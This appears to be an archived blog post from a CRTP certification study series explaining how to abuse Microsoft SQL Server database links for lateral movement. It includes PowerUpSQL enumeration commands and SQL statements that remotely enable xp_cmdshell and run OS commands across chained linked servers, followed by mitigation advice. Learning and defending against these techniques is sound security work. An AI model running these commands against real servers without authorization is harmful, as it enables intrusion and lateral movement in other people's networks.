# The Road to CRTP Cert - Part 30

- **Source URL:** https://medium.com/@dineshkumaar478/the-road-to-crtp-cert-part-30-7f87ad387a35?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250401143222/https://medium.com/@dineshkumaar478/the-road-to-crtp-cert-part-30-7f87ad387a35
- **Fetched:** 2026-12-22
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9236 (id 9236)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# The Road to CRTP Cert - Part 30

**Introduction**


Dear Professionals, welcome back to “The Road to CRTP Blog” series! In our previous post, we explored **Privilege Escalation Across Domain Trusts using ADCS**, let’s shift our attention to **Trust Abuse via MSSQL Servers**.

Let’s continue this exciting journey towards CRTP success!

**Trust Abuse via MSSQL Servers**


Microsoft SQL (MSSQL) servers are widely used in enterprise environments, often deployed across Windows domains. Their integration with Active Directory makes them a common target for lateral movement during penetration tests and red team engagements. Since domain users can be assigned different database roles, attackers can abuse these permissions for privilege escalation and network traversal.

For enumeration and exploitation, we will leverage **PowerUpSQL**, a powerful tool that helps identify misconfigurations and execute attacks on SQL Servers. You can find the tool here: [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL).

**Discovery: Finding SQL Servers in the Domain**


Before exploiting MSSQL servers, we need to identify their presence in the domain.

## SPN Scanning (Finding MSSQL Instances)

SQL Servers register Service Principal Names (SPNs) in Active Directory. We can leverage this to identify SQL instances:

`Get-SQLInstanceDomain`
## Check Accessibility

Once MSSQL instances are found, we check their accessibility:

`Get-SQLConnectionTestThreaded`
To test all discovered instances for accessibility:

`Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -Verbose`
## Gather Additional Information

To retrieve detailed information about each SQL Server:

`Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose`
**Abusing Database Links for Lateral Movement**


## Understanding Database Links

SQL **Database Links** allow one SQL Server to access external data sources, including:

- Other SQL Servers (linked servers)
- OLE DB data sources (external databases)

When database links exist between SQL servers, an attacker can execute stored procedures across them, even across **forest trusts**, enabling further compromise.

## Enumerating Database Links

**Finding Linked Servers**

Use PowerUpSQL to check for linked SQL servers:

`Get-SQLServerLink -Instance mssql -Verbose`
Or, manually via SQL query:

`SELECT * FROM master..sysservers;`
## Enumerating Database Links via Queries

The `OPENQUERY()` function allows execution of queries on a linked database:

`SELECT * FROM openquery("sql1",'SELECT * FROM master..sysservers');`
To enumerate multiple linked servers, we use PowerUpSQL:

`Get-SQLServerLinkCrawl -Instance mssql -Verbose`
## Chaining Linked Server Queries

If SQL Servers are linked in a chain, we can query deeper:

`SELECT * FROM openquery("sql1",'SELECT * FROM openquery("mgmt",''SELECT * FROM master..sysservers'')');`
**Executing Commands via Database Links**


## Enabling `xp_cmdshell` for OS Command Execution

To execute system commands, `xp_cmdshell` must be enabled. If it’s disabled but **rpcout** is enabled, we can enable `xp_cmdshell` remotely:

`EXECUTE('sp_configure ''xp_cmdshell'',1;RECONFIGURE;') AT "eu-sql";`
## Executing Commands on a Target SQL Server

Using PowerUpSQL, we can run OS commands remotely:

`Get-SQLServerLinkCrawl -Instance mssql -Query "EXEC master..xp_cmdshell 'whoami'" -QueryTarget essos-sql`
## **Executing Nested Queries for Deep Lateral Movement**

If there are multiple linked SQL servers in a chain, we can execute OS commands across them:

`SELECT * FROM openquery("sql1",'SELECT * FROM openquery("mgmt",''SELECT * FROM openquery("essos-sql.essos.local",''''SELECT @@version as version; EXEC master..xp_cmdshell "powershell whoami"''''')'')');`
**Conclusion**


SQL Server misconfigurations, especially **Database Links** and **xp\_cmdshell**, offer strong opportunities for lateral movement in Windows domains. By leveraging tools like PowerUpSQL, attackers can exploit these weaknesses to move across networks and escalate privileges. Organizations should regularly audit SQL Server permissions, disable unnecessary features, and monitor unusual activity to prevent such abuses.

**Mitigation Recommendations:**


✅ Restrict **xp\_cmdshell** usage.

✅ Monitor **linked server** configurations.

✅ Use **strong authentication** for MSSQL accounts.

✅ Regularly audit domain user roles in SQL Server.

✅ Apply **least privilege principle** to database users.

By addressing these issues, organizations can significantly reduce their attack surface and prevent unauthorized access through MSSQL abuse.

**Thank you for taking the time to read my blog. Wishing you a joyful learning experience ahead!**
